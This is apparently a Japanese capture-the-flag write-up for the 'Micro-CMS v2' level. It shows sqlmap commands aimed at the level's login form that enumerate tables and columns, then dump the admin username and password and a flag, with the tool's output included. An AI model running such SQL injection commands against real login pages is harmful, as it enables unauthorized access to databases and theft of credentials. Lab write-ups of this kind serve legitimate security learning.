# Micro-CMS v2

## login画面

ユーザー/パスワードがわからない。

SQLiで攻撃できないsqlmapで調べる。

まずは、どんなテーブルがあるか見てみると、level2データベースにadminsテーブルがあることがわかった。
```bash
$ sqlmap --url http://35.227.24.107/1ad67d1019/login --data="username=aaa&password=bbb" --tables
...
Database: level2                                                 
[2 tables]                                                       
+----------------------------------------------------+           
| admins                                             |           
| pages                                              |           
+----------------------------------------------------+
...
```


level2データベースのadminsテーブルのカラム名を見てみる。
```bash
$ sqlmap --url http://35.227.24.107/1ad67d1019/login --data="username=aaa&password=bbb" -D level2 -T admins --columns

Database: level2
Table: admins
[3 columns]
+----------+--------------+
| Column   | Type         |
+----------+--------------+
| id       | int(11)      |
| password | varchar(256) |
| username | varchar(256) |
+----------+--------------+
```

```bash
$ sqlmap --url http://35.227.24.107/1ad67d1019/login --data="username=aaa&password=bbb" -D level2 -T admins --columns -C id,paddword,username --dump
Database: level2                                                                    
Table: admins                             
[1 entry]                                 
+----+----------+----------+                                                        
| id | password | username |                                                        
+----+----------+----------+    
| 1  | denis    | tomika   |    
+----+----------+----------+  
```

```bash
$ sqlmap --url http://35.227.24.107/1ad67d1019/login --data="username=aaa&password=bbb" -D level2 -T admins --columns -C id,paddword,username --dump-all

^FLAG^b34a83142e86b570420f2d4bcad0b7d29f9060bbcfdb464c3d8f732597
716759$FLAG$
```